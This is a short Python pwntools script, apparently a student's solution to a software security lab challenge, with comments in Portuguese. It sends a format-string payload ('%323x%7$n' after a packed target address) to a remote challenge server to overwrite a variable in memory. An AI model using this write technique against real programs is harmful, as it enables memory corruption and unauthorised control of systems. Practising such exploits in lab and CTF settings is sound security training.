from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25194

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/04_match_value")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg = p32(target_address) + b'%323x' + b'%7$n'   # Little-endian Em x86 o byte menos siguinificativo vem primeiro, então o endereço fica invertido.

s.sendline(msg)
resposta = s.recvall()

print(resposta)